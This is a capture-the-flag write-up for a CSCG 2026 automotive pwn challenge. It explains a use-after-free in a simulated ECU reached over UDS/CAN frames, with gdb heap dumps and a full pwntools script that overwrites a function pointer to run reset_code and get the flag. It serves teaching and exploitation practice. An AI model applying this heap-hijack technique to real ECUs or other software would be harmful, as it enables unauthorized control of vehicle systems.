---
layout: default
title: "CSCG 2026 - canopysaurus"
category: "pwn - medium"
tags: [x86-64, automotive, heap]
date: 2026-12-01
notable: true
---

<pre class="article-toc">
    ~ {{ page.title }} ~

    <span class="toc-rule">--[ Table of contents</span>
      <span class="toc-num">1</span> - <a href="#the-ecu">The ECU</a>
      <span class="toc-num">2</span> - <a href="#communicating-via-can-frames">Communicating via CAN frames</a>
      <span class="toc-num">3</span> - <a href="#the-uaf-vulnerability">The UAF vulnerability</a>
      <span class="toc-num">4</span> - <a href="#the-exploit-path">The exploit path</a>
      <span class="toc-num">5</span> - <a href="#debugging-through-gdb">Debugging through gdb</a>
    <span class="toc-rule">~.~.~.~.~.~.~.~.~.~.~.~.~.~.~.~.~.~.~</span>
</pre>

### The ECU 

This is an automotive challenge including the source code for an ECU (Electronic Control Unit), we compile and run the binary which is used for debugging and it opens a tcp port for us to connect where we actually interact with the challenge
Our goal is to call reset_code() which in turn gives us the flag, only NX is enabled
The server accepts only CAN ids 0x7df (broadcast request) and 0x7e0 (physical request), and answers on 0x7e8.
data[0] is the ISO-TP single-frame PCI byte: its low nibble is the UDS payload length. The server passes data[1:1+len] to process_uds_request, so the maximum UDS payload is 7 bytes, which means that 8+ byte writes are achieved used multiple payloads 

### Communicating via CAN frames

We communicate with the ECU by sending CAN frames defined in the challenge source code:

```
typedef uint32_t canid_t;

struct can_frame {
    canid_t can_id; 
    uint8_t can_dlc;      
    uint8_t __pad;
    uint8_t __res0;
    uint8_t __res1;
    uint8_t data[8];      
} __attribute__((packed));
```
data[0] is the ISO-TP single-frame PCI byte: its low nibble is the UDS payload length. The server passes data[1:1+len] to process_uds_request, so the maximum UDS payload is 7 bytes, which means that 8+ byte writes are achieved used multiple payloads 

We can use various UDS services that are defined in the source code through opcodes in the beginning of our CAN frame: 
```
static void process_uds_request(uint8_t *data, uint8_t len) {
    if (len < 1) return;

    uint8_t sid = data[0];
    printf("\n[DCU] >>> Received SID 0x%02X (len=%d)\n", sid, len);

    switch (sid) {
        case SID_DIAG_SESSION_CTRL:
            handle_diag_session_ctrl(data, len);
            break;
        case SID_SECURITY_ACCESS:
            handle_security_access(data, len);
            break;
        case SID_READ_DID:
            handle_read_did(data, len);
            break;
        case SID_WRITE_DID:
            handle_write_did(data, len);
            break;
        case SID_CLEAR_DTC:
            handle_clear_dtc(data, len);
            break;
        case SID_READ_DTC:
            handle_read_dtc(data, len);
            break;
        case SID_REQUEST_DOWNLOAD:
            handle_request_download(data, len);
            break;
        case SID_TRANSFER_DATA:
            handle_transfer_data(data, len);
            break;
        case SID_ROUTINE_CTRL:
            handle_routine_control(data, len);
            break;
        default:
            printf("[DCU] Unknown service 0x%02X\n", sid);
            send_negative_response(sid, NRC_SERVICE_NOT_SUPPORTED);
            break;
    }
    fflush(stdout);
}
```

These are the services that we use to solve the challenge:
```
0x10 - handle_diag_session_ctrl(): enter extended session (we can only call 0x31 and 0x34 in an extended session)
0x34 - handle_request_download(): allocate a dtc_entry_t struct on the heap
0x14 - handle_clear_dtc(): frees DTC entries
0x31 - handle_routine_control(): multi chunk DID write
0x19 - handle_read_dtc(): calls report_fn pointer
```

Relevant structs (source code):
```
dtc_entry_t (80 bytes):
[0-3] dtc_code
[4-5] status
[5-6] severity
[6-8] occurence_count
[8-16] report_fn <-- function pointer
[16-72] description
[72-80] pad


did_record_t (80 bytes):
[0-2] did_id
[2-4] data_len
[4-68] data <-- controlled write target
[68-69] writable
[69-80] padding
```

handle_request_download() allocates a dtc_entry struct (80 bytes) on the heap which will end up in the tcache when freed:

### The UAF vulnerability

handle_clear_dtc() frees DTC entries but does not clear dtc_table[], does not null the pointers, and does not decrement dtc_count
```
for (int i = 0; i < dtc_count; i++) {
    if (dtc_table[i]) {
        free(dtc_table[i]);
    }
}
```
dtc_table[0] still points to the freed 80 byte chunk

handle_read_dtc() still walks dtc_table and, for entries whose status matches the mask, calls:
entry->report_fn(entry);
If we can reclaim the freed chunk and write a chosen function pointer at report_fn (offset 8), we can hijack control flow. Because reset_code() has the same signature:
`void reset_code(dtc_entry_t *)` we can point report_fn at it

### The exploit path

So this is what we work with:
1. UAF: create a DTC, free it, then allocate another 80 byte object, it lands at the same address.
2. Controlled heap write: routine 0xFF01 (handle_routine_control) accumulates up to 96 bytes into the global ext_write.buffer, then on completion memcpys it into rec->data, which starts at chunk offset 4.
3. Callback trigger: handle_read_dtc subfunction 0x02 checks entry->status & mask. We set status = 0xff and send mask 0xff.
4. Static target: the binary is does not have PIE enabled so reset_code = 0x4014bf is stable across runs.

we send the following payload:
`b'\xff\x01\x01\x00' + p64(0x4014bf)`
Since rec->data starts at chunk +4, this writes:
```
chunk +4 status = 0xff
chunk +5 severity = 0x01
chunk +6 occurrence_count = 0x0001
chunk +8 report_fn = 0x4014bf  (reset_code)
```

Our exact requests to the ECU are as follows:
```
1) 0x10 0x03 -> enter extended session
2) 0x34 0x20 0x01 0x11 0x22 0x33 0xff -> create dtc 0x112233, severity 1, status 0xff
3) 0x14 0xff 0xff 0xff -> free all dtcs
4) 0x31 0x01 0xff 0x01 0x12 0x34 0x0c -> start routine 0xff01, DID 0x1234, length 12
5) (0x31 0x03 0xff 0x01) * 4 -> send the 12 byte buffer in 3 byte chunks
6) 0x19 0x02 0xff -> read DTCs with mask 0xff and trigger report_fn
```

### Debugging through gdb

allocation of a dtc entry (report_fn -> default_dtc_report() by default):
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x000101ff00112233    ......"3
0x000000000ac2a2a8    0x0000000000401451    .....@.Q    [ ← <default_dtc_report+0000> push rbp] (in ecu_sim)
0x000000000ac2a2b0    0x313178302d435444    11x0-CTD
0x000000000ac2a2b8    0x0000000033333232    ....3322
0x000000000ac2a2c0    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤  x/i 0x401451
   0x401451 <default_dtc_report>:       push   rbp
gef➤
```

free the dtc_entry:
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
0x000000000ac2a018    0x0000000000000001    ........
        ↓        [...]        ↓
0x000000000ac2a0b0    0x000000000ac2a2a0    ........    [ ← 0x000000000000ac2a] (in [heap])
0x000000000ac2a0b8    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x000000000000ac2a    .......*
0x000000000ac2a2a8    0x5cff7c2b70ee8d81    \.|+p...
0x000000000ac2a2b0    0x313178302d435444    11x0-CTD
0x000000000ac2a2b8    0x0000000033333232    ....3322
0x000000000ac2a2c0    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤ heap bins
───────────────────────────── Tcachebins for thread 1 ─────────────────────────────
Tcachebins[idx=4, size=0x60, count=1] ←  Chunk(addr=0xac2a2a0, size=0x60, flags=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA)
```

malloc(80) in the DID branch, before memset:
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x000000000000ac2a    .......*
0x000000000ac2a2a8    0x0000000000000000    ........
0x000000000ac2a2b0    0x313178302d435444    11x0-CTD
0x000000000ac2a2b8    0x0000000033333232    ....3322
        ↓        [...]        ↓
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤  heap bins
───────────────────────────── Tcachebins for thread 1 ─────────────────────────────
All tcachebins are empty
```

after memset(rec, 0, 80):
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤ heap bins
───────────────────────────── Tcachebins for thread 1 ─────────────────────────────
All tcachebins are empty
```

After did_id, data_len, writable writes, before memcpy:
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x00000000000c1234    .......4
0x000000000ac2a2a8    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a2e0    0x0000000100000000    ........
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤  heap bins
───────────────────────────── Tcachebins for thread 1 ─────────────────────────────
All tcachebins are empty
```

After memcpy(rec->data, buffer, 12):
```
gef➤  vis
0x000000000ac2a000    0x0000000000000000    ........   Chunk[0], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a008    0x0000000000000291    ........
0x000000000ac2a010    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a288    0x0000000000000000    ........
0x000000000ac2a290    0x0000000000000000    ........   Chunk[1], Flag=PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
0x000000000ac2a298    0x0000000000000061    .......a
0x000000000ac2a2a0    0x000101ff000c1234    .......4
0x000000000ac2a2a8    0x00000000004014bf    .....@..    [ ← <reset_code+0000> push rbp] (in ecu_sim)
0x000000000ac2a2b0    0x0000000000000000    ........
        ↓        [...]        ↓
0x000000000ac2a2e0    0x0000000100000000    ........
0x000000000ac2a2e8    0x0000000000000000    ........
0x000000000ac2a2f0    0x0000000000000000    ← Top Chunk
0x000000000ac2a2f8    0x0000000000020d11    ← Top Chunk Size
gef➤
───────────────────────────── Tcachebins for thread 1 ─────────────────────────────
All tcachebins are empty
```

full exploit:

~~~ solve.py ~~~
```
#!/usr/bin/env python3
from pwn import *

send = lambda x: io.send(x)
sendl = lambda x: io.sendline(x)
senda = lambda a, x: io.sendafter(a, x)
sendla = lambda a, x: io.sendlineafter(a, x)
recvu = lambda x: io.recvuntil(x)
recvl = lambda: io.recvline()
recv = lambda *args, **kwargs: io.recv(*args, **kwargs)

elf = ELF('./ecu_sim')

HOST, PORT = '0.0.0.0', 18088
context(log_level='debug', binary=elf, terminal=["tmux", "split-window", "-h"], gdbinit='/home/achilla/.gdbinit-gef.py')

gdbscript = '''
set pagination off
b handle_request_download
b handle_clear_dtc
b handle_routine_control
b handle_write_did
b handle_read_dtc
b handle_diag_session_ctrl
'''

def start():
	if args.GDB:
		gdb.attach('ecu_sim', gdbscript)
		input('[GDB] set breakpoints and continue in the GDB pane, then press Enter...')
	return remote(HOST, PORT)

io = start()

CAN_ID = 0x7df
RESET_CODE_ADDR = elf.sym['reset_code']

# Build a 16-byte CAN frame for a UDS payload: CAN ID + DLC + ISO-TP PCI byte
# (single-frame length) + payload padded to 8 data bytes.
def can_frame(uds):
    payload = flat([
        p32(CAN_ID),
        p8(len(uds) + 1),
        b'\x00' * 3,
        p8(len(uds)),
        uds.ljust(7, b'\x00')
        ])
    return payload
		
# Read one 16-byte CAN response frame and return (can_id, dlc, data payload).
def recv_frame():
	data = io.recvn(16)
	return u32(data[:4]), data[4], data[8:8 + data[4]]

# Consume response frames until one from ECU (0x7e8) has the expected positive
# response SID prefix, keeping request/response flow synchronized.
def wait_resp(prefix):
	while True:
		cid, dlc, payload = recv_frame()
		assert cid == 0x7E8, hex(cid)
		if payload[0] == prefix:
			return payload

# UDS 0x10 03: enter extended diagnostic session, required for 0x34/0x31.
def extended_session():
	send(can_frame(b'\x10\x03'))
	wait_resp(0x50)

# UDS 0x34: allocate a DTC entry (victim). Its 0x60 heap chunk contains
# report_fn, which we later hijack through the dangling dtc_entry struct pointer.
def add_dtc():
	send(can_frame(b'\x34\x20\x01\x11\x22\x33\xff'))
	wait_resp(0x74)

# UDS 0x14 ffffff: free all DTC entries but leave dtc_table[]/dtc_count uncleared,
# creating the use-after-free primitive.
def clear_dtcs():
	send(can_frame(b'\x14\xff\xff\xff'))
	wait_resp(0x54)

# UDS 0x31 01 routine ff01: start multi-frame write to DID 0x1234 with total_len.
# This sets up server-side state so ext_write_chunk can send the payload.
def ext_write_start(total_len):
	send(can_frame(b'\x31\x01\xff\x01\x12\x34' + p8(total_len)))
	wait_resp(0x71)

# UDS 0x31 03 routine ff01: send one 3-byte data chunk. On the final chunk the
# server allocates/updates a DID record (same 0x60 size) and copies the buffer
# into rec->data (chunk+4), reclaiming the freed DTC and overwriting report_fn.
def ext_write_chunk(chunk):
	send(can_frame(b'\x31\x03\xff\x01' + chunk))
	wait_resp(0x71)

# UDS 0x19 02 ff: read DTCs by status mask. The dangling DTC entry now has
# status=0xff and report_fn=reset_code, so the server calls reset_code(entry),
# which streams /flag.txt back as 0xff prefixed CAN frames.
def read_dtc_report():
	send(can_frame(b'\x19\x02\xff'))
	wait_resp(0x59)


extended_session()
add_dtc()
clear_dtcs()

buf = b'\xff\x01\x01\x00' + p64(RESET_CODE_ADDR)
ext_write_start(len(buf))
for off in range(0, len(buf), 3):
	ext_write_chunk(buf[off:off + 3])

read_dtc_report()

io.interactive()
```

flag output (7 bytes every time after the 0xff bytes):
```
\xe8\x07\x00\x00\x08\x00\x00\x00\xffFLAG{lo\xe8\x07\x00\x00\x08\x00\x00\x00\xffcal_fla\xe8\x07\x00\x00\x03\x00\x00\x00\xffg}\x00\x00\x00\x00\x00
```
